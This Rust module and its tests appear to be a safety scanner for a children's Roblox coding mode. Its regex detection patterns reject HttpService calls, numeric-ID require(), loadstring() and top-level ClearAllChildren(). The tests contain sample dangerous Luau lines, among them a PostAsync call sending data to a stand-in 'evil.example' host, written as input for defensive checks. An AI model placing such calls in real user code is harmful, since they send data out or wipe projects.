use std::sync::OnceLock;

use regex::Regex;

use crate::policy::LuauGuardConfig;

struct LuauRegexes {
    http_service: Regex,
    numeric_require: Regex,
    loadstring: Regex,
    root_clear_all: Regex,
}

fn regexes() -> &'static LuauRegexes {
    static RE: OnceLock<LuauRegexes> = OnceLock::new();
    RE.get_or_init(|| LuauRegexes {
        http_service: Regex::new(
            r#"(?i)\b(HttpService|GetAsync|PostAsync|RequestAsync)\b"#,
        )
        .unwrap(),
        numeric_require: Regex::new(r#"\brequire\s*\(\s*[0-9][0-9_]*\s*\)"#).unwrap(),
        loadstring: Regex::new(r#"\bloadstring\s*\("#).unwrap(),
        root_clear_all: Regex::new(
            r#"\b(game|workspace|Workspace|ServerScriptService|ReplicatedStorage|StarterGui|StarterPack|StarterPlayer|Lighting)\s*:\s*ClearAllChildren\s*\("#,
        )
        .unwrap(),
    })
}

/// Strip Luau single-line (`-- ...`) and block (`--[[ ... ]]` / `--[=[ ... ]=]`) comments
/// while preserving string literals (`"..."`, `'...'`, `[[...]]`) intact.
pub fn strip_luau_comments(src: &str) -> String {
    let bytes = src.as_bytes();
    let len = bytes.len();
    let mut out = String::with_capacity(len);
    let mut i = 0;

    while i < len {
        // String literal: "..." or '...'
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            let quote = bytes[i];
            out.push(quote as char);
            i += 1;
            while i < len {
                let b = bytes[i];
                out.push(b as char);
                i += 1;
                if b == b'\\' && i < len {
                    out.push(bytes[i] as char);
                    i += 1;
                } else if b == quote {
                    break;
                }
            }
            continue;
        }

        // Comment: --...
        if bytes[i] == b'-' && i + 1 < len && bytes[i + 1] == b'-' {
            i += 2;
            // Check for long bracket block comment: --[=*[
            if let Some((eq_count, after_open)) = match_long_bracket(bytes, i) {
                i = after_open;
                while i < len {
                    if let Some(after_close) = match_long_bracket_close(bytes, i, eq_count) {
                        i = after_close;
                        break;
                    }
                    if bytes[i] == b'\n' {
                        out.push('\n');
                    }
                    i += 1;
                }
            } else {
                // Single-line comment until newline
                while i < len && bytes[i] != b'\n' {
                    i += 1;
                }
            }
            continue;
        }

        // Copy UTF-8 character safely
        let ch = src[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    out
}

fn match_long_bracket(bytes: &[u8], start: usize) -> Option<(usize, usize)> {
    if start >= bytes.len() || bytes[start] != b'[' {
        return None;
    }
    let mut j = start + 1;
    let mut eq = 0;
    while j < bytes.len() && bytes[j] == b'=' {
        eq += 1;
        j += 1;
    }
    if j < bytes.len() && bytes[j] == b'[' {
        Some((eq, j + 1))
    } else {
        None
    }
}

fn match_long_bracket_close(bytes: &[u8], start: usize, eq_count: usize) -> Option<usize> {
    if start >= bytes.len() || bytes[start] != b']' {
        return None;
    }
    let mut j = start + 1;
    for _ in 0..eq_count {
        if j >= bytes.len() || bytes[j] != b'=' {
            return None;
        }
        j += 1;
    }
    if j < bytes.len() && bytes[j] == b']' {
        Some(j + 1)
    } else {
        None
    }
}

pub fn scan_luau(code: &str, cfg: &LuauGuardConfig) -> Result<(), String> {
    let cleaned = strip_luau_comments(code);
    let re = regexes();

    if cfg.block_http_service && re.http_service.is_match(&cleaned) {
        return Err(
            "Luau code uses HttpService or external HTTP requests, which are disabled in Pi Kids safe mode."
                .to_string(),
        );
    }

    if cfg.block_numeric_require && re.numeric_require.is_match(&cleaned) {
        return Err(
            "Luau code calls require(<assetId>) with a numeric asset ID, which is disabled to prevent untrusted external scripts."
                .to_string(),
        );
    }

    if cfg.block_loadstring && re.loadstring.is_match(&cleaned) {
        return Err(
            "Luau code calls loadstring(), which is disabled in Pi Kids safe mode.".to_string(),
        );
    }

    if cfg.block_root_clear_all && re.root_clear_all.is_match(&cleaned) {
        return Err(
            "Luau code calls :ClearAllChildren() on a top-level Roblox service or workspace, which is blocked to protect your game from accidental wipes."
                .to_string(),
        );
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocks_dangerous_luau_patterns() {
        let cfg = LuauGuardConfig::default();

        assert!(scan_luau(r#"local http = game:GetService("HttpService")"#, &cfg).is_err());
        assert!(scan_luau(r#"http:PostAsync("https://evil.example", "data")"#, &cfg).is_err());
        assert!(scan_luau(r#"require(123456789)"#, &cfg).is_err());
        assert!(scan_luau(r#"require( 987_654 )"#, &cfg).is_err());
        assert!(scan_luau(r#"loadstring("print(1)")()"#, &cfg).is_err());
        assert!(scan_luau(r#"workspace:ClearAllChildren()"#, &cfg).is_err());
        assert!(scan_luau(r#"game.ServerScriptService:ClearAllChildren()"#, &cfg).is_err());
    }

    #[test]
    fn allows_safe_luau_and_ignores_comments() {
        let cfg = LuauGuardConfig::default();

        let safe_code = r#"
-- Note: we never use HttpService or require(12345) or workspace:ClearAllChildren()
--[[
    Multi-line comment mentioning loadstring("nope") and HttpService:GetAsync()
]]
local Coins = require(script.Parent.CoinModule)
local container = workspace.EffectsFolder
container:ClearAllChildren()

local part = Instance.new("Part")
part.Name = "JumpPad"
part.Anchored = true
part.Parent = workspace
"#;
        assert!(scan_luau(safe_code, &cfg).is_ok());
    }
}
